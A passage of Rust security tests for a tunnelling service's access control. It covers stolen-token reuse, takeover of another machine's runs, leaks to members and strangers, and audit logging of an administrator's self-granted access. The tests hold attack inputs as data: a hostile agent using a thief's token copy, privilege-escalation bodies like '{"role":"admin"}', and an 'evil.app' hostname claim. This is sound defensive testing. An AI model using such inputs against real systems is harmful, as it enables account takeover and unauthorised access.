    let wiki = info(alice.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await);
    assert!(wiki.tags.contains(&TEAM_A.to_string()), "{wiki:?}");
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/users/{}", cast.alice.id), Some(&cast.admin), json!({ "tags": [] })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    // Her machine can't put it on a new tunnel, nor on wiki again, nor swap it in by id.
    assert_eq!(outcome(&alice.rpc(&Rpc::Register(private("wiki2", &[TEAM_A]))).await), "forbidden");
    assert_eq!(outcome(&alice.rpc(&Rpc::Register(private("wiki", &[TEAM_A]))).await), "forbidden");
    let by_id = RegisterTunnel { id: Some(wiki.id.clone()), ..private("wiki", &[TEAM_A, TEAM_B]) };
    assert_eq!(outcome(&alice.rpc(&Rpc::Register(by_id)).await), "forbidden");
    // A reconnect sends no visibility: whatever tags come with it, the stored ones stay. A tunnel's
    // tags are its own, so wiki keeps team:a until someone changes it (docs/USERS.md).
    let reconnect = RegisterTunnel { id: Some(wiki.id.clone()), visibility: None, tags: vec![TEAM_B.into()], ..hostile::http("wiki") };
    let again = info(alice.rpc(&Rpc::Register(reconnect)).await);
    assert_eq!((again.visibility, again.tags.clone()), (Some(Visibility::Private), wiki.tags.clone()), "{again:?}");
    // She can still take it off.
    let fewer = info(alice.rpc(&Rpc::Register(private("wiki", &[]))).await);
    assert_eq!(fewer.tags, vec![cast.alice.personal_tag.clone()]);
    // svc-1's tags are an administrator's to change; its machine can't widen them either.
    let (s, v) = env.api_json("PATCH", &format!("/api/v1/agents/{}", cast.svc_1.id), Some(&cast.mallory.api), json!({ "tags": [TEAM_A] })).await;
    assert_eq!((s, code(&v.to_string()).as_str()), (StatusCode::NOT_FOUND, "not_found"), "{v}");
    assert_eq!(outcome(&svc.rpc(&Rpc::Register(private("svc-two", &[TEAM_SVC, TEAM_A]))).await), "forbidden");
}

/// ISO-C1, S5. What the server holds private, a machine's token can't make public: a stolen copy of
/// Alice's agent token (her laptop's `config.json`) re-registering her private `wiki` as public
/// would open it to everyone (EXC-01) without Alice or an administrator doing anything.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_machines_token_cannot_turn_a_private_tunnel_public() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());
    assert_eq!(env.tunnel_get(&host, "/", "", false).await.status, StatusCode::UNAUTHORIZED, "the control: Eve is kept out");
    let id = wiki["id"].as_str().unwrap().to_string();

    // The thief connects as another run of the machine and asks for it to be public.
    let thief = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("thiefthiefthiefthiefthie")).await.unwrap();
    let r = thief.rpc(&Rpc::Register(RegisterTunnel { id: Some(id.clone()), visibility: Some(Visibility::Public), ..hostile::http("wiki") })).await;
    let (s, v) = env.api("GET", &format!("/api/v1/tunnels/{id}"), Some(&cast.admin)).await;
    assert_eq!(s, StatusCode::OK);
    let visibility = v["visibility"].clone();
    // Then the thief goes and Alice's real agent comes back and restores its tunnels.
    drop(thief);
    env.eventually("Alice's agent to come back and settle wiki", std::time::Duration::from_secs(60), || async {
        let (s, v) = env.api("GET", &format!("/api/v1/tunnels/{id}"), Some(&cast.admin)).await;
        agent_view(&env, &cast, &cast.laptop_a.id).await["connected"] == true && (s == StatusCode::NOT_FOUND || v["status"] == "connected")
    })
    .await;
    let eve = env.tunnel_get(&host, "/", "", false).await;
    let (still, _) = env.api("GET", &format!("/api/v1/tunnels/{id}"), Some(&cast.admin)).await;
    assert_eq!(
        visibility, "protected",
        "the server made Alice's private tunnel public for her token's holder ({r:?}); after her agent came back the tunnel is {still} \
         and Eve gets {} {}; Alice's app saw {} requests",
        eve.status,
        eve.error.unwrap_or_default(),
        app.hits()
    );
    assert_eq!(app.hits(), 0);
    assert_ne!(outcome(&r), "tunnel", "{r:?}");
}

/// The agents' view of one machine, as an administrator sees it.
async fn agent_view(env: &Env, cast: &Cast, id: &str) -> Value {
    let (_, v) = env.api("GET", "/api/v1/agents", Some(&cast.admin)).await;
    v["agents"].as_array().unwrap().iter().find(|a| a["id"] == id).cloned().unwrap_or_else(|| panic!("no agent {id}: {v}"))
}

/// ISO-C5, S5, P2, P7. A connection joins only its own agent's runs. Mallory's machine, and
/// Alice's second machine, naming the instance of Alice's run on `laptop-a` (as a join or as a
/// take-over) neither displace it nor get any of its traffic. Alice's own token from a new run
/// replaces her run visibly (the old connection is closed) unless the machine turned replicas on,
/// which only its owner or an administrator can. The run's instance id is shown nowhere.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn a_connection_joins_only_its_own_agents_runs() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-run").await;
    let instance = "aliceinstance0000000000a";
    let run = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance(instance)).await.unwrap();
    let site = info(run.rpc(&Rpc::Register(RegisterTunnel { visibility: Some(Visibility::Public), ..hostile::http("site") })).await);
    run.serve(&site.id, app.port);
    // The certificate is issued after the registration answers; until then a TLS hello for the
    // name is refused with an `AccessDenied` alert (LR-36).
    run.rpc(&Rpc::CertStatus { hostname: site.hostname.clone(), wait_ms: 30_000 }).await;
    let fetch = || async { env.get_public(&site.hostname, "/").await };
    assert_eq!(fetch().await.2, "alice-run", "the control: her run serves it");

    // A second machine of Alice's (P2) gets its own token; Mallory has hers.
    let (s, v) = env.api_json("POST", "/api/v1/enrollments", Some(&cast.admin), json!({ "owner_user_id": cast.alice.id, "allow_public": true })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, json!({ "enrollment_token": v["enrollment_token"], "agent_name": "laptop-a2" })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let second = v["agent_token"].as_str().unwrap().to_string();
    let decoy = CountingApp::start("not-alice").await;
    for (who, token) in [("Mallory's machine", &cast.laptop_m.token), ("Alice's other machine", &second)] {
        for hello in [Hello::instance(instance), Hello { instance: Some("intruderintruderintruder".into()), replaces: Some(instance.into()) }] {
            let other = HostileAgent::connect(&env, token, hello.clone()).await.unwrap_or_else(|s| panic!("{who}: {s}"));
            other.serve(&site.id, decoy.port);
            // It can't claim the tunnel by registering it either.
            let r = other.rpc(&Rpc::Register(RegisterTunnel { id: Some(site.id.clone()), ..hostile::http("site") })).await;
            assert_eq!(outcome(&r), "not_found", "{who} {hello:?}");
            for _ in 0..8 {
                assert_eq!(fetch().await.2, "alice-run", "{who} {hello:?}");
            }
            assert_eq!(other.opened(&site.id), 0, "{who} with {hello:?} got Alice's traffic");
            assert!(!run.is_closed(), "{who} with {hello:?} displaced Alice's run");
            let a = agent_view(&env, &cast, &cast.laptop_a.id).await;
            assert_eq!((a["connections"].as_u64(), a["runs"].as_u64()), (Some(1), Some(1)), "{who} {hello:?}: {a}");
        }
    }
    assert_eq!(decoy.hits(), 0);
    // Mallory can't turn replicas on for Alice's machine, so nobody can serve beside her run.
    let (s, _) = env.api_json("PATCH", &format!("/api/v1/agents/{}", cast.laptop_a.id), Some(&cast.mallory.api), json!({ "replicas": true })).await;
    assert_eq!(s, StatusCode::NOT_FOUND);
    // The run's instance id appears in nothing the API shows, even to the machine's owner.
    for (token, path) in [(&cast.alice.api, "/api/v1/agents"), (&cast.admin, "/api/v1/agents"), (&cast.admin, "/metrics")] {
        let (_, _, text) = env.mgmt_text(path, Some(token), None).await;
        assert!(!text.contains(instance), "{path} shows the instance");
    }
    let (_, _, page) = env.mgmt_text(&format!("/machines/{}", cast.laptop_a.id), None, Some(&cast.alice.cookie)).await;
    assert!(page.contains("laptop-a") && !page.contains(instance), "the machine page shows the instance");

    // With Alice's own token (a thief's copy), a new run replaces hers, and that shows: her
    // connection is closed and the machine's page says it connected again.
    let before = agent_view(&env, &cast, &cast.laptop_a.id).await;
    let thief = HostileAgent::connect(&env, &cast.laptop_a.token, Hello::instance("thiefthiefthiefthiefthie")).await.unwrap();
    env.eventually("Alice's run to be closed", std::time::Duration::from_secs(10), || async { run.is_closed() }).await;
    let after = agent_view(&env, &cast, &cast.laptop_a.id).await;
    assert_eq!((after["runs"].as_u64(), after["connections"].as_u64()), (Some(1), Some(1)), "{after}");
    assert_ne!(before["remote_addr"], after["remote_addr"], "the take-over shows as a new connection: {before} {after}");
    drop(thief);
}

/// ISO-C3, P4. No field of any form or JSON body lets a member change their own role, status,
/// tags or limits, or anyone's: Mallory tries each writable route an administrator uses, with extra
/// and unexpected fields, through the API and through pages with her own CSRF token. Nothing
/// changes. The control: an administrator's same request takes.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn members_cannot_give_themselves_what_only_administrators_give() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let m = &cast.mallory;
    let mallory = Cred::Bearer(m.api.clone());
    let mine = format!("/api/v1/users/{}", m.id);
    let laptop_m = format!("/api/v1/agents/{}", cast.laptop_m.id);
    let svc = format!("/api/v1/agents/{}", cast.svc_1.id);
    let refused: Vec<(&str, &str, String)> = vec![
        ("PATCH", &mine, r#"{"role":"admin"}"#.into()),
        ("PATCH", &mine, r#"{"role":"admin","disabled":false,"tags":["team:a"]}"#.into()),
        ("PATCH", &mine, r#"{"tags":["team:a","team:svc"]}"#.into()),
        ("PATCH", &mine, format!(r#"{{"tags":["{}"]}}"#, cast.alice.personal_tag)),
        ("PATCH", &laptop_m, r#"{"tags":["team:a"]}"#.into()),
        ("PATCH", &svc, r#"{"tags":["team:a"]}"#.into()),
        ("POST", "/api/v1/enrollments", format!(r#"{{"owner_user_id":"{}"}}"#, cast.alice.id)),
        ("POST", "/api/v1/enrollments", r#"{"tags":["team:svc"]}"#.into()),
        ("POST", "/api/v1/tags", r#"{"name":"team:mallory"}"#.into()),
        ("PATCH", "/api/v1/tags/team:a", r#"{"access":false}"#.into()),
        ("DELETE", "/api/v1/tags/team:a", String::new()),
        ("POST", "/api/v1/tag-rules", r#"{"source":"local","claim":"email","value":"mallory@example.com","tag":"team:a"}"#.into()),
        ("POST", "/api/v1/hostnames", format!(r#"{{"hostname":"evil.app.{BASE}","owner_user_id":"{}"}}"#, m.id)),
        ("POST", "/api/v1/users", r#"{"email":"sock@example.com","role":"admin","password":"correct horse battery"}"#.into()),
        ("POST", "/api/v1/users/{alice}/password", String::new()),
        ("POST", "/api/v1/invitations", r#"{"email":"sock@example.com","role":"admin","tags":["team:a"]}"#.into()),
    ];
    for (method, path, body) in &refused {
        let path = path.replace("{alice}", &cast.alice.id);
        let (s, _, text) = call(&env, method, &path, &mallory, body).await;
        assert!(matches!(s, StatusCode::FORBIDDEN | StatusCode::NOT_FOUND | StatusCode::BAD_REQUEST), "{method} {path} {body} as Mallory: {s} {text}");
        assert!(matches!(code(&text).as_str(), "forbidden" | "not_found" | "invalid_request"), "{method} {path}: {text}");
    }
    // Fields a token or a pass doesn't have are ignored: what she makes is hers, as a member.
    let (s, _, text) = call(&env, "POST", "/api/v1/tokens", &mallory, &format!(r#"{{"name":"x","user_id":"{}","role":"admin"}}"#, cast.alice.id)).await;
    assert_eq!(s, StatusCode::CREATED, "{text}");
    let token: Value = serde_json::from_str(&text).unwrap();
    let (_, me) = env.api("GET", "/api/v1/me", token["token"].as_str()).await;
    assert_eq!((me["user"]["id"].as_str(), me["user"]["role"].as_str()), (Some(m.id.as_str()), Some("member")), "{me}");
    let (s, _, text) = call(&env, "POST", "/api/v1/enrollments", &mallory, r#"{"allow_public":true,"default_private":false,"owner_user_id":null}"#).await;
    assert_eq!(s, StatusCode::CREATED, "{text}");

    // Through pages, with her own token: each is refused or sends her to her own account.
    let t = csrf(&env, &m.cookie).await;
    let me_path = format!("/users/{}", m.id);
    let pages: Vec<(String, String)> = vec![
        (me_path.clone(), format!("csrf={t}&action=admin")),
        (me_path.clone(), format!("csrf={t}&action=tags&tags=team%3Aa")),
        (format!("/users/{}", cast.alice.id), format!("csrf={t}&action=disable")),
        (format!("{me_path}/tags"), format!("csrf={t}&tag=team%3Aa")),
        (format!("{me_path}/tags"), format!("csrf={t}&tag=team%3Anew&create=team%3Anew")),
        (format!("/agents/{}/tags", cast.laptop_m.id), format!("csrf={t}&tag=team%3Aa")),
        (format!("/agents/{}/tags", cast.svc_1.id), format!("csrf={t}&tag=team%3Aa&base=team%3Asvc")),
        ("/enrollments".into(), format!("csrf={t}&owner={}", cast.alice.id)),
        ("/enrollments".into(), format!("csrf={t}&tag=team%3Asvc")),
        ("/enrollments".into(), format!("csrf={t}&create=team%3Amine&tag=team%3Amine")),
        ("/tags".into(), format!("csrf={t}&name=team%3Amallory")),
        ("/tags/access".into(), format!("csrf={t}&name=team%3Aa")),
        ("/tags/delete".into(), format!("csrf={t}&name=team%3Aa")),
        ("/hostnames".into(), format!("csrf={t}&hostname=evil.app.{BASE}&owner={}", m.id)),
        ("/users".into(), format!("csrf={t}&email=sock%40example.com&role=admin")),
        ("/account/tokens".into(), format!("csrf={t}&name=y&user_id={}&role=admin", cast.alice.id)),
    ];
    for (path, form) in &pages {
        let (s, location, html) = call(&env, "POST", path, &Cred::Cookie(m.cookie.clone()), form).await;
        let refused = s == StatusCode::BAD_REQUEST || s == StatusCode::FORBIDDEN || (s == StatusCode::SEE_OTHER && location == "/account");
        // A new API token is hers to make; its extra fields are ignored (checked below).
        assert!(refused || (path == "/account/tokens" && s == StatusCode::OK), "POST {path} {form} as Mallory: {s} {location} {}", html.chars().take(300).collect::<String>());
    }

    // Nothing changed for her, for Alice, for svc-1 or for the tags.
    let (_, v) = env.api("GET", &mine, Some(&cast.admin)).await;
    assert_eq!((v["role"].as_str(), v["disabled"].as_bool(), v["tags"].clone()), (Some("member"), Some(false), json!([])), "{v}");
    let (_, v) = env.api("GET", &format!("/api/v1/users/{}", cast.alice.id), Some(&cast.admin)).await;
    assert_eq!((v["role"].as_str(), v["disabled"].as_bool(), v["tags"].clone()), (Some("member"), Some(false), json!([TEAM_A])), "{v}");
    assert_eq!(agent_view(&env, &cast, &cast.svc_1.id).await["tags"], json!([TEAM_SVC]));
    let (_, v) = env.api("GET", "/api/v1/tags", Some(&cast.admin)).await;
    let tags: Vec<(String, bool)> = v["tags"].as_array().unwrap().iter().map(|t| (t["name"].as_str().unwrap().to_string(), t["access"].as_bool().unwrap())).collect();
    assert_eq!(tags.len(), 3, "{v}");
    assert!(tags.iter().all(|(_, access)| *access), "{v}");
    let (_, v) = env.api("GET", "/api/v1/hostnames", Some(&cast.admin)).await;
    assert_eq!(v["hostnames"], json!([]), "{v}");
    let (_, v) = env.api("GET", "/api/v1/users", Some(&cast.admin)).await;
    assert!(!v.to_string().contains("sock@example.com"), "{v}");
    let (_, v) = env.api("GET", "/api/v1/tokens", Some(&cast.alice.api)).await;
    assert_eq!(v["tokens"].as_array().map(Vec::len), Some(1), "Alice got no token of Mallory's making: {v}");
    assert_eq!(env.api("GET", "/api/v1/me", Some(&cast.alice.api)).await.0, StatusCode::OK);

    // The control: an administrator's request does what Mallory's didn't.
    let (s, v) = env.api_json("PATCH", &mine, Some(&cast.admin), json!({ "tags": [TEAM_B] })).await;
    assert_eq!((s, v["tags"].clone()), (StatusCode::OK, json!([TEAM_B])), "{v}");
}

/// Every string in `text` from `secrets`, except those the request itself named in `path` (a
/// "not found" that repeats what was asked tells nothing).
fn found<'a>(path: &str, text: &str, secrets: &'a [String]) -> Vec<&'a str> {
    secrets.iter().filter(|s| !path.contains(s.as_str()) && text.contains(s.as_str())).map(String::as_str).collect()
}

/// ISO-C6, S2, L03, L04, EXC-01, EXC-06. Whatever Mallory and Eve can read on the management host
/// (pages, the API, `/metrics`, the audit log, history and checks, error pages) never names
/// Alice's or `svc-1`'s private tunnels, their hostnames, targets or ids, their machines, or the
/// target of any tunnel. Public tunnels are discoverable by members (EXC-01), never by Eve. The
/// controls: Alice's pages and an administrator's `/metrics` name them.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn nothing_a_member_or_a_stranger_can_see_names_another_members_tunnels() {
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", "[monitoring]\ncheck_interval_secs = 10\n").await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice").await;
    let echo = common::tcp_echo_app().await;
    let shop = format!("qshopz.app.{BASE}");
    env.api_json("POST", "/api/v1/hostnames", Some(&cast.admin), json!({ "hostname": shop, "owner_user_id": cast.alice.id })).await;
    let port = app.port.to_string();
    let wiki = cast.add(&env, &cast.laptop_a, &[&port, "--name", "qwikiz", "--tag", TEAM_A, "--probe-path", "/qprobez"]).await;
    let site = cast.add(&env, &cast.laptop_a, &[&port, "--name", "qsitez", "--public"]).await;
    let store = cast.add(&env, &cast.laptop_a, &[&port, "--hostname", &shop]).await;
    let db = cast.add(&env, &cast.laptop_a, &[&echo.port.to_string(), "--tcp", "--name", "qdbz"]).await;
    let svc = HostileAgent::connect(&env, &cast.svc_1.token, Hello::default()).await.unwrap();
    let svc_app = info(svc.rpc(&Rpc::Register(RegisterTunnel { target: "http://10.9.8.7:6543".into(), ..private("qsvcz", &[TEAM_SVC]) })).await);
    let hers = CountingApp::start("mallory").await;
    let mine = cast.add(&env, &cast.laptop_m, &[&hers.port.to_string(), "--name", "mallorys", "--public"]).await;
    // Checks have run, and traffic has been counted.
    env.eventually("the server's checks of Alice's tunnels", std::time::Duration::from_secs(60), || async {
        let (_, _, html) = env.mgmt_text(&format!("/tunnels/{}", wiki["id"].as_str().unwrap()), None, Some(&cast.alice.cookie)).await;
        html.contains("passed")
    })
    .await;
    assert_eq!(env.get_public(&hostname(site["public_url"].as_str().unwrap()), "/").await.0, StatusCode::OK);

    let ids = |v: &Value| [v["id"].as_str().unwrap().to_string(), v["name"].as_str().unwrap().to_string(), hostname(v["public_url"].as_str().unwrap_or_default())];
    let mut private_things: Vec<String> = [&wiki, &store, &db].iter().flat_map(|v| ids(v)).collect();
    private_things.retain(|s| !s.is_empty());
    private_things.extend([shop.clone(), svc_app.id.clone(), svc_app.name.clone(), svc_app.hostname.clone(), "qprobez".into()]);
    private_things.extend([cast.laptop_a.id.clone(), cast.svc_1.id.clone(), "laptop-a".into(), "svc-1".into(), cast.alice.personal_tag.clone()]);
    // Targets are for those who manage a tunnel, public or not.
    let targets: Vec<String> = vec![format!("127.0.0.1:{port}"), format!("127.0.0.1:{}", echo.port), "10.9.8.7".into()];
    let public_things: Vec<String> = ids(&site).to_vec();
    let mut for_mallory: Vec<String> = private_things.clone();
    for_mallory.extend(targets.clone());
    let mut for_eve = for_mallory.clone();
    for_eve.extend(public_things.clone());
    for_eve.extend(ids(&mine));

    let mallory_pages = ["/", "/machines", "/health", "/health?period=24h", "/account", "/account/codes", "/password", "/hostnames", "/tags", "/audit", "/users",
        "/settings", "/cli?code=AAAA-BBBB", &format!("/machines/{}", cast.laptop_m.id), &format!("/tunnels/{}", mine["id"].as_str().unwrap()),
        &format!("/tunnels/{}", wiki["id"].as_str().unwrap()), &format!("/machines/{}", cast.laptop_a.id), "/tunnels/qwikiz", "/nothing-here"];
    let api_paths = ["/api/v1/tunnels", "/api/v1/shared", "/api/v1/agents", "/api/v1/hostnames", "/api/v1/users", "/api/v1/me", "/api/v1/tokens",
        "/api/v1/ssh-keys", "/api/v1/authorities", "/api/v1/status", "/api/v1/audit", "/api/v1/tags", "/api/v1/tag-rules", "/api/v1/invitations",
        "/metrics", "/api/v1/server/upgrade", &format!("/api/v1/tunnels/{}", wiki["id"].as_str().unwrap()), "/api/v1/tunnels/qwikiz", "/api/v1/connect/qdbz"];
    let mut leaks = Vec::new();
    for path in mallory_pages {
        let (_, _, text) = env.mgmt_text(path, None, Some(&cast.mallory.cookie)).await;
        let f = found(path, &text, &for_mallory);
        if !f.is_empty() {
            leaks.push(format!("Mallory's page {path}: {f:?}"));
        }
        let (_, _, text) = env.mgmt_text(path, None, None).await;
        let f = found(path, &text, &for_eve);
        if !f.is_empty() {
            leaks.push(format!("Eve's page {path}: {f:?}"));
        }
    }
    let (_, v) = env.api_json("POST", "/api/v1/passes", Some(&cast.mallory.api), json!({})).await;
    let pass = v["pass"].as_str().unwrap().to_string();
    for path in api_paths {
        for (who, token, secrets) in [("Mallory", Some(cast.mallory.api.as_str()), &for_mallory), ("Mallory's pass", Some(pass.as_str()), &for_mallory), ("Eve", None, &for_eve)] {
            let (_, _, text) = env.mgmt_text(path, token, None).await;
            let f = found(path, &text, secrets);
            if !f.is_empty() {
                leaks.push(format!("{who}'s {path}: {f:?}"));
            }
        }
    }
    // A tunnel host that isn't there gets no certificate, so no page at all.
    assert!(env.try_connect(&format!("nothing.{BASE}"), env.https_port).await.is_err());
    assert!(leaks.is_empty(), "{}", leaks.join("\n"));

    // EXC-01's edge: members discover public tunnels (with their owner), and only those.
    let (_, v) = env.api("GET", "/api/v1/shared", Some(&cast.mallory.api)).await;
    let shared: Vec<&str> = v["tunnels"].as_array().unwrap().iter().filter_map(|t| t["name"].as_str()).collect();
    assert_eq!(shared, ["qsitez"], "{v}");
    // The checks said only a status: L03.
    let (_, _, html) = env.mgmt_text(&format!("/tunnels/{}", wiki["id"].as_str().unwrap()), None, Some(&cast.alice.cookie)).await;
    assert!(html.contains("HTTP 200 for /qprobez") && !html.contains("alice</"), "the check shows more than a status line");

    // The controls: Alice sees her own, an administrator's /metrics names them.
    let (_, _, home) = env.mgmt_text("/", None, Some(&cast.alice.cookie)).await;
    assert!(["qwikiz", "qsitez", "qdbz", shop.as_str()].iter().all(|n| home.contains(n)), "Alice's tunnels page");
    let (_, _, metrics) = env.mgmt_text("/metrics", Some(&cast.admin), None).await;
    assert!(metrics.contains("qwikiz") && metrics.contains(&cast.laptop_a.id), "the administrator's metrics");
}

/// ISO-I8, S7. Root, an administrator, reaches none of Alice's private tunnels by his role: the
/// sign-in page refuses him, the tunnel asks him to sign in, a connect pass finds nothing, and
/// nothing reaches her app. Each way he could give himself access then works, and the audit log
/// names him and what he did: giving himself a tag, turning a tag's access back on, and taking
/// over Alice's account with a new password.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_administrator_reaches_no_private_tunnel_by_his_role() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let echo = common::tcp_echo_app().await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    cast.add(&env, &cast.laptop_a, &[&echo.port.to_string(), "--tcp", "--name", "db", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());
    let pass = |token: String| {
        let env = &env;
        async move { env.api_json("POST", "/api/v1/passes", Some(&token), json!({})).await.1["pass"].as_str().unwrap().to_string() }
    };
    let root_pass = pass(cast.root.api.clone()).await;

    let refused = tunnel_cookie(&env, &host, &cast.root.cookie).await.expect_err("Root opened wiki by his role");
    assert_eq!(refused.status, StatusCode::FORBIDDEN, "{}", refused.html);
    assert_eq!(env.tunnel_get(&host, "/", "", false).await.status, StatusCode::UNAUTHORIZED);
    let (s, v) = env.api("GET", "/api/v1/connect/db", Some(&root_pass)).await;
    assert_eq!((s, code(&v.to_string()).as_str()), (StatusCode::NOT_FOUND, "not_found"), "{v}");
    let (_, v) = env.api("GET", "/api/v1/shared", Some(&cast.root.api)).await;
    assert_eq!(v["tunnels"], json!([]), "{v}");
    assert_eq!(app.hits(), 0);
    // The control: Alice gets in both ways.
    let cookie = tunnel_cookie(&env, &host, &cast.alice.cookie).await.expect("Alice opens wiki");
    assert_eq!(env.tunnel_get(&host, "/", &cookie, false).await.body, "alice-wiki");
    assert_eq!(env.api("GET", "/api/v1/connect/db", Some(&pass(cast.alice.api.clone()).await)).await.0, StatusCode::OK);

    let audit = || async {
        let (_, v) = env.api("GET", "/api/v1/audit?limit=1000", Some(&cast.admin)).await;
        v["entries"].as_array().unwrap().clone()
    };
    let logged = |entries: &[Value], actor: &str, action: &str, resource: &str, detail: &str| {
        entries.iter().any(|e| e["actor"] == actor && e["action"] == action && e["resource"].as_str().unwrap_or_default().contains(resource) && e["detail"].as_str().unwrap_or_default().contains(detail))
    };
    assert!(logged(&audit().await, &cast.root.id, "tunnel.denied", &host, ""), "the refusal is in the audit log");

    // 1. He gives himself team:a.
    let me = format!("/api/v1/users/{}", cast.root.id);
    let (s, v) = env.api_json("PATCH", &me, Some(&cast.root.api), json!({ "tags": [TEAM_A] })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(tunnel_cookie(&env, &host, &cast.root.cookie).await.is_ok(), "with the tag he gets in");
    let entries = audit().await;
    assert!(logged(&entries, &cast.root.id, "user.tags", &cast.root.id, TEAM_A), "giving himself team:a isn't in the audit log");
    assert!(logged(&entries, &cast.root.id, "tunnel.sign_in", &host, ""), "his sign-in to wiki isn't in the audit log");
    env.api_json("PATCH", &me, Some(&cast.root.api), json!({ "tags": [] })).await;

    // 2. A tag on the tunnel that grants no access, turned back on.
    env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.root.api), json!({ "access": false })).await;
    assert!(tunnel_cookie(&env, &host, &cast.alice.cookie).await.is_ok(), "Alice still gets in through her personal tag");
    let (s, v) = env.api_json("PATCH", "/api/v1/tags/team:a", Some(&cast.root.api), json!({ "access": true })).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    assert!(logged(&audit().await, &cast.root.id, "tag.access", TEAM_A, "on"), "turning team:a's access on isn't in the audit log");

    // 3. He takes over Alice's account: a new password, which ends her sessions.
    let (s, v) = env.api("POST", &format!("/api/v1/users/{}/password", cast.alice.id), Some(&cast.root.api)).await;
    assert_eq!(s, StatusCode::OK, "{v}");
    let as_alice = sign_in(&env, &cast.alice.email, v["password"].as_str().unwrap()).await;
    assert!(tunnel_cookie(&env, &host, &as_alice).await.is_ok());
    let entries = audit().await;
    assert!(logged(&entries, &cast.root.id, "user.password_reset", &cast.alice.id, ""), "the reset isn't in the audit log");
    assert!(logged(&entries, &cast.alice.id, "session.login", &cast.alice.id, "password"), "the sign-in that followed isn't");
    assert_eq!(env.ui("/", Some(&cast.alice.cookie), None).await.status, StatusCode::SEE_OTHER, "Alice's own session ended, so she can tell");
}

/// ISO-I8, S7. An invitation is a way an administrator gives access: the tags it carries become the
/// new account's. The audit log names those tags, as it does when he assigns them directly.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn an_invitations_tags_are_in_the_audit_log() {
    let smtp = common::FakeSmtp::start().await;
    let env = Env::with_settings(Tls::DevCa, "trusted_proxies = [\"127.0.0.1/32\"]", &smtp.config()).await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice-wiki").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let host = hostname(wiki["public_url"].as_str().unwrap());

    // Root invites a second address of his own with team:a.
    let (s, v) = env.api_json("POST", "/api/v1/invitations", Some(&cast.root.api), json!({ "email": "root+2@example.com", "tags": [TEAM_A] })).await;
    assert_eq!(s, StatusCode::CREATED, "{v}");
    let code = smtp.wait_for("root+2@example.com", 1).await.code();
    let password = "another long password";
    let accepted = env.ui("/invite/accept", None, Some(&[("code", code.as_str()), ("display_name", ""), ("password", password), ("repeat", password)])).await;
    let cookie = accepted.cookie.unwrap_or_else(|| panic!("{}", accepted.html));
    assert!(tunnel_cookie(&env, &host, &cookie).await.is_ok(), "the invited account opens wiki");

    let (_, v) = env.api("GET", "/api/v1/audit?limit=1000", Some(&cast.admin)).await;
    let entries = v["entries"].as_array().unwrap();
    let (_, users) = env.api("GET", "/api/v1/users", Some(&cast.admin)).await;
    let new = users["users"].as_array().unwrap().iter().find(|u| u["email"] == "root+2@example.com").unwrap()["id"].as_str().unwrap().to_string();
    assert_eq!(users["users"].as_array().unwrap().iter().find(|u| u["id"] == new.as_str()).unwrap()["tags"], json!([TEAM_A]));
    let invitation: Vec<&Value> = entries.iter().filter(|e| e["action"].as_str().unwrap_or_default().starts_with("invitation.")).collect();
    assert!(!invitation.is_empty(), "{v}");
    // On the invitation itself, or as the new account's tags.
    let says = |e: &&Value| e["detail"].as_str().unwrap_or_default().contains(TEAM_A);
    let about_new = |e: &&Value| e["resource"] == new.as_str() || e["detail"].as_str().unwrap_or_default().contains("root+2@example.com");
    assert!(
        invitation.iter().any(says) || entries.iter().filter(about_new).any(|e| e["action"] == "user.tags" && says(&e)),
        "nothing in the audit log says the invitation gave team:a: {invitation:?}"
    );
}

/// ISO-I7. A credential does only its own job: an enrollment token enrolls once; the agent gateway
/// takes only agent tokens; a user's API token carries the role they have now and ends with the
/// account; a management session sent to a tunnel opens nothing and never reaches the app.
#[tokio::test(flavor = "multi_thread", worker_threads = 4)]
async fn each_credential_does_only_its_own_job() {
    let env = server().await;
    let cast = Cast::new(&env).await;
    let app = CountingApp::start("alice").await;
    let wiki = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "wiki", "--tag", TEAM_A]).await;
    let site = cast.add(&env, &cast.laptop_a, &[&app.port.to_string(), "--name", "site", "--public"]).await;
    let (wiki_host, site_host) = (hostname(wiki["public_url"].as_str().unwrap()), hostname(site["public_url"].as_str().unwrap()));

    // An enrollment token works once.
    let (_, v) = env.api_json("POST", "/api/v1/enrollments", Some(&cast.mallory.api), json!({})).await;
    let enrollment = json!({ "enrollment_token": v["enrollment_token"], "agent_name": "once" });
    let (s, first) = env.api_json("POST", "/api/v1/enroll", None, enrollment.clone()).await;
    assert_eq!(s, StatusCode::CREATED, "{first}");
    let (s, v) = env.api_json("POST", "/api/v1/enroll", None, enrollment).await;
